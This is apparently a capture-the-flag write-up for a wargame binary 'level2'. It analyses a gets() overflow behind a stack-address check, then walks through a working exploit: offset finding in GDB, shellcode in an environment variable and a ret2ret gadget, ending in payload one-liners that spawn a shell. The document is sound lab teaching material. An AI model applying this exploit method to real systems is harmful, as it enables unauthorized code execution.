# Assembly Analysis for level2

## 1. `main` Function — Calls `p`

```assembly
0x0804853f <+0>:    push   ebp
0x08048540 <+1>:    mov    ebp,esp
0x08048542 <+3>:    and    esp,0xfffffff0
0x08048545 <+6>:    call   0x80484d4 <p>
0x0804854a <+11>:   leave
0x0804854b <+12>:   ret
```

- `main` does nothing except call a function named `p`.
- The actual vulnerable logic lives inside `p`.
- The address of the final `ret` instruction (`0x0804854b`) will later be
  reused as part of a `ret2ret` technique.

## 2. `p` Function — Buffer, `gets()`, and a Stack-Address Check

```assembly
0x080484d4 <+0>:    push   ebp
0x080484d5 <+1>:    mov    ebp,esp
0x080484d7 <+3>:    sub    esp,0x68
0x080484da <+6>:    mov    eax,ds:0x8049860
0x080484df <+11>:   mov    DWORD PTR [esp],eax
0x080484e2 <+14>:   call   0x80483b0 <fflush@plt>
0x080484e7 <+19>:   lea    eax,[ebp-0x4c]
0x080484ea <+22>:   mov    DWORD PTR [esp],eax
0x080484ed <+25>:   call   0x80483c0 <gets@plt>
0x080484f2 <+30>:   mov    eax,DWORD PTR [ebp+0x4]
0x080484f5 <+33>:   mov    DWORD PTR [ebp-0xc],eax
0x080484f8 <+36>:   mov    eax,DWORD PTR [ebp-0xc]
0x080484fb <+39>:   and    eax,0xb0000000
0x08048500 <+44>:   cmp    eax,0xb0000000
0x08048505 <+49>:   jne    0x8048527 <p+83>
0x08048507 <+51>:   mov    eax,0x8048620
0x0804850c <+56>:   mov    edx,DWORD PTR [ebp-0xc]
0x0804850f <+59>:   mov    DWORD PTR [esp+0x4],edx
0x08048513 <+63>:   mov    DWORD PTR [esp],eax
0x08048516 <+66>:   call   0x80483a0 <printf@plt>
0x0804851b <+71>:   mov    DWORD PTR [esp],0x1
0x08048522 <+78>:   call   0x80483d0 <_exit@plt>
0x08048527 <+83>:   lea    eax,[ebp-0x4c]
0x0804852a <+86>:   mov    DWORD PTR [esp],eax
0x0804852d <+89>:   call   0x80483f0 <puts@plt>
0x08048532 <+94>:   lea    eax,[ebp-0x4c]
0x08048535 <+97>:   mov    DWORD PTR [esp],eax
0x08048538 <+100>:  call   0x80483e0 <strdup@plt>
0x0804853d <+105>:  leave
0x0804853e <+106>:  ret
```

- `gets()` reads into a stack buffer with no length check — the same
  vulnerability class as `level1`.
- After the read, the value just above the buffer on the stack
  (`[ebp+0x4]`, a caller-controlled/overwritten value) is masked with
  `0xb0000000` and compared against it:

  ```c
  if ((check & 0xb0000000) == 0xb0000000) {
      printf("(%p)\n", check);
      exit(1);
  }
  ```

- This blocks any value whose upper bits match the stack's address range
  (`0xb0000000`–`0xbfffffff` on this system). In other words: **the program
  refuses to let the overwritten return address point back into the stack**,
  which rules out the straightforward "overflow + jump into the buffer"
  attack used in `level1`.
- Since the shellcode can no longer live in the stack buffer, it must be
  placed somewhere else — here, in an **environment variable** — and reached
  **indirectly**, without ever putting a raw stack address in EIP.

## 3. Finding the EIP Offset

```text
$ (gdb) r
AAAABBBBCCCCDDDD...ZZZZaaaa...zzzz
Program received signal SIGSEGV, Segmentation fault.
0x55555555 in ?? ()
```

- A unique 4-byte-per-letter pattern was sent as input.
- EIP ended up as `0x55555555` ("UUUU"), and a small offset-finder script
  mapped that value back to its position in the pattern: **offset 80**.

```text
$ python -c 'print "a"*80+"BBBB"' > /tmp/payload_level2
(gdb) r < /tmp/payload_level2
Program received signal SIGSEGV, Segmentation fault.
0x42424242 in ?? ()
```

- Confirms the saved return address starts exactly at byte 80.

## 4. Hiding the Shellcode in an Environment Variable

```text
$ env -i exploit=$(python -c 'print "\x90"*1000+"<shellcode>/bin/sh"') gdb level2
```

- `env -i` clears the inherited environment and sets only `exploit`, so GDB
  (and later the target binary) only sees a controlled, minimal environment.
- The variable's value is a long **NOP sled** (`\x90` repeated) followed by
  shellcode that spawns `/bin/sh`. The NOP sled makes a slightly imprecise
  jump still land somewhere that slides into the real shellcode.
- Environment variables live in memory alongside the stack, but their
  address isn't computed from user input — it's obtained in advance via GDB
  — so this path avoids writing a stack address through the vulnerable
  comparison in `p`.

## 5. Locating the Environment Variable in Memory

```text
(gdb) b *main+12
(gdb) r
a
(gdb) p getenv("exploit")
$1 = 0xbffffbeb "\220\220\220\220..."
```

- A breakpoint is set just before `main`'s final `ret`, so the program's
  environment is fully set up by the time execution stops.
- `getenv("exploit")` returns the exact address of the NOP sled inside the
  `exploit` environment variable — more reliable than manually scanning
  `environ`.

## 6. The `ret2ret` Technique

- The check in `p` only inspects the **value written as the return
  address** when it's used directly — but the exploit never needs to put a
  stack address there as the *final* destination of execution; it only
  needs *control flow* to eventually reach the NOP sled.
- Idea: overwrite the saved return address with the address of an existing
  **`ret` instruction** already in the binary (the one at the end of `main`,
  `0x0804854b`), instead of jumping directly to the environment variable.
- When `p` returns, execution lands on this borrowed `ret`. That instruction
  simply **pops the next stack value and jumps to it** — which is exactly
  where the address of the NOP sled / shellcode has been placed.
- This indirection (`ret2ret`) lets the final destination be reached without
  ever writing it as the value checked in `p`.

## 7. Building the Exploit Payload

```text
$ python -c 'print "a"*80+"\x4b\x85\x04\x08"+"\xeb\xfb\xff\xbf"' > /tmp/exploit
```

- `"a"*80` — padding up to the saved return address.
- `"\x4b\x85\x04\x08"` — address of the borrowed `ret` instruction
  (`0x0804854b`, little-endian).
- `"\xeb\xfb\xff\xbf"` — address inside the NOP sled / `exploit` environment
  variable (`0xbffffbeb`, little-endian), popped and jumped to by the
  borrowed `ret`.

## 8. Execution

```text
$ cat /tmp/exploit - | env -i exploit=$(python -c 'print "\x90"*1000+"<shellcode>/bin/sh"') ./level2
whoami
level3
```

- The same `exploit` environment variable used while locating the address in
  GDB must be set again here, so the address found earlier still points to
  the NOP sled at runtime.
- `cat payload - ` sends the exploit bytes first, then keeps stdin open for
  interactive commands once the shell spawns.
- Execution: overflow → saved return address = `ret` gadget → that `ret` pops
  the next value (NOP sled address) → lands in the NOP sled → slides into
  the shellcode → `execve("/bin/sh", ...)` → shell with `level3` privileges.

## Conclusion

`level2` adds a check that rejects any overwritten return address pointing
into the stack, blocking the direct "overflow into buffer" approach used in
`level1`. The exploit instead hides shellcode (preceded by a large NOP sled)
inside an environment variable, finds that variable's address with GDB, and
uses a `ret2ret` gadget (an existing `ret` instruction in the binary) to pop
and jump to it indirectly — without ever writing a stack address as the
return address checked by `p`. This yields a shell with `level3` privileges.

**Exploit:**
```bash
python -c 'print "a"*80+"\x4b\x85\x04\x08"+"\xeb\xfb\xff\xbf"' > /tmp/exploit
cat /tmp/exploit - | env -i exploit=$(python -c 'print "\x90"*1000+"<shellcode>/bin/sh"') ./level2
```
